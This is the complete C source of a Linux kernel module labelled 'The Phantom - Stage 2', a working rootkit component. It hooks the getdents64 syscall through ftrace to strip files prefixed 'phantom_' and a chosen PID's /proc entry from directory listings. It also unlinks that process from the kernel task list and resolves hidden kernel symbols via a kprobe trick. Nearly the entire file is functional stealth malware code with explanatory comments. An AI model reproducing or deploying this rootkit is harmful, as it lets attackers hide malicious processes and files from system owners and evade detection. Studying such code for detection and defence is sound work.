#include <linux/init.h>
#include <linux/module.h>
#include <linux/moduleparam.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/ftrace.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/string.h>
#include <linux/list.h>
#include <linux/rculist.h>
#include <linux/sched.h>
#include <linux/pid.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Ori");
MODULE_DESCRIPTION("The Phantom - Stage 2: ftrace getdents64 Hooking & DKOM Process Hiding");

#define HIDE_PREFIX "phantom_"

/* Module parameter so we can pass the PID we want to hide at load time */
static int target_pid = -1;
module_param(target_pid, int, 0644);
MODULE_PARM_DESC(target_pid, "PID of the process to hide");

static char target_pid_str[16] = {0};

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
typedef asmlinkage long (*orig_getdents64_t)(const struct pt_regs *regs);

static orig_getdents64_t orig_getdents64;
static unsigned long target_addr;

/*
 * Unlink a process from the global task list (DKOM).
 * This removes it from tools that walk task_struct->tasks
 * (like ps, top, and /proc listing).
 */
static int hide_task_from_list(int pid)
{
    struct pid *pid_struct;
    struct task_struct *task;

    rcu_read_lock();
    pid_struct = find_vpid(pid);
    if (!pid_struct) {
        rcu_read_unlock();
        return -ESRCH;
    }

    task = pid_task(pid_struct, PIDTYPE_PID);
    if (!task) {
        rcu_read_unlock();
        return -ESRCH;
    }

    /* Safely unlink without LIST_POISON and without touching the scheduler */
    list_del_rcu(&task->tasks);
    INIT_LIST_HEAD(&task->tasks);

    rcu_read_unlock();
    return 0;
}

/*
 * This is the actual hook that replaces __x64_sys_getdents64.
 * We call the real syscall first, then filter out any directory
 * entries that start with our hide prefix (and also the target
 * PID folder under /proc) before giving the results back to user space.
 */
static asmlinkage long hook_getdents64(const struct pt_regs *regs)
{
    struct linux_dirent64 __user *user_dirent = (struct linux_dirent64 __user *)regs->si;
    struct linux_dirent64 *kbuf = NULL;
    struct linux_dirent64 *curr = NULL;
    long ret, offset = 0;

    /* Call the original syscall. The within_module check in the
     * ftrace thunk prevents us from recursing into ourselves. */
    ret = orig_getdents64(regs);
    if (ret <= 0)
        return ret;

    /* Copy the directory listing into kernel space so we can
     * safely inspect and modify it. */
    kbuf = kzalloc(ret, GFP_KERNEL);
    if (!kbuf)
        return ret;

    if (copy_from_user(kbuf, user_dirent, ret)) {
        kfree(kbuf);
        return ret;
    }

    /* Walk through every dirent and remove the ones we want to hide.
     * When we find a match we slide the rest of the buffer forward
     * and shrink the total length. */
    while (offset < ret) {
        bool hide_file, hide_pid;

        curr = (struct linux_dirent64 *)((char *)kbuf + offset);
        hide_file = (strncmp(curr->d_name, HIDE_PREFIX, strlen(HIDE_PREFIX)) == 0);
        hide_pid  = (target_pid_str[0] != '\0' && strcmp(curr->d_name, target_pid_str) == 0);

        if (hide_file || hide_pid) {
            unsigned short reclen = curr->d_reclen;
            long remaining = ret - (offset + reclen);

            if (remaining > 0)
                memmove(curr, (char *)curr + reclen, remaining);

            ret -= reclen;
            /* Don't advance offset – the next entry just moved
             * into the current position. */
            continue;
        }
        offset += curr->d_reclen;
    }

    /* Write the cleaned-up buffer back to user space. */
    if (copy_to_user(user_dirent, kbuf, ret))
        pr_err("phantom: copy_to_user failed\n");

    kfree(kbuf);
    return ret;
}

/*
 * ftrace trampoline. When the traced function is about to run
 * we redirect the instruction pointer to our hook, but only if
 * the call didn't come from inside this module (avoids recursion).
 */
static void notrace fh_ftrace_thunk(unsigned long ip, unsigned long parent_ip,
                                    struct ftrace_ops *ops,
                                    struct ftrace_regs *fregs)
{
    struct pt_regs *regs = ftrace_get_regs(fregs);

    if (!within_module(parent_ip, THIS_MODULE))
        regs->ip = (unsigned long)hook_getdents64;
}

static struct ftrace_ops fops = {
    .func = fh_ftrace_thunk,
    .flags = FTRACE_OPS_FL_SAVE_REGS
           | FTRACE_OPS_FL_RECURSION
           | FTRACE_OPS_FL_IPMODIFY,
};

/*
 * Resolve a kernel symbol by name. We temporarily plant a kprobe
 * on kallsyms_lookup_name itself to get its address, then use it
 * to look up whatever we actually need.
 */
static unsigned long resolve_symbol(const char *name)
{
    struct kprobe kp = { .symbol_name = "kallsyms_lookup_name" };
    kallsyms_lookup_name_t lookup_fn;

    if (register_kprobe(&kp) < 0)
        return 0;

    lookup_fn = (kallsyms_lookup_name_t)kp.addr;
    unregister_kprobe(&kp);

    return lookup_fn(name);
}

static int __init phantom_init(void)
{
    int err;

    /* If a target PID was given, hide it from the task list first */
    if (target_pid > 0) {
        snprintf(target_pid_str, sizeof(target_pid_str), "%d", target_pid);
        err = hide_task_from_list(target_pid);
        if (err)
            pr_err("phantom: failed to unlink PID %d (err=%d)\n", target_pid, err);
        else
            pr_info("phantom: unlinked PID %d from task_struct->tasks\n", target_pid);
    }

    /* Find the address of the real getdents64 syscall. */
    target_addr = resolve_symbol("__x64_sys_getdents64");
    if (!target_addr) {
        pr_err("phantom: failed to resolve __x64_sys_getdents64\n");
        return -ENOENT;
    }

    orig_getdents64 = (orig_getdents64_t)target_addr;

    /* Tell ftrace we only care about this one instruction pointer. */
    err = ftrace_set_filter_ip(&fops, target_addr, 0, 0);
    if (err) {
        pr_err("phantom: ftrace_set_filter_ip failed (%d)\n", err);
        return err;
    }

    /* Activate the hook. */
    err = register_ftrace_function(&fops);
    if (err) {
        pr_err("phantom: register_ftrace_function failed (%d)\n", err);
        ftrace_set_filter_ip(&fops, target_addr, 1, 0);
        return err;
    }

    pr_info("phantom: loaded successfully (getdents64 @ %px, target_pid=%d)\n",
            (void *)target_addr, target_pid);
    return 0;
}

static void __exit phantom_exit(void)
{
    /* Clean up: unregister the ftrace ops and clear the filter. */
    unregister_ftrace_function(&fops);
    ftrace_set_filter_ip(&fops, target_addr, 1, 0);
    pr_info("phantom: getdents64 unhooked and unloaded cleanly.\n");
}

module_init(phantom_init);
module_exit(phantom_exit);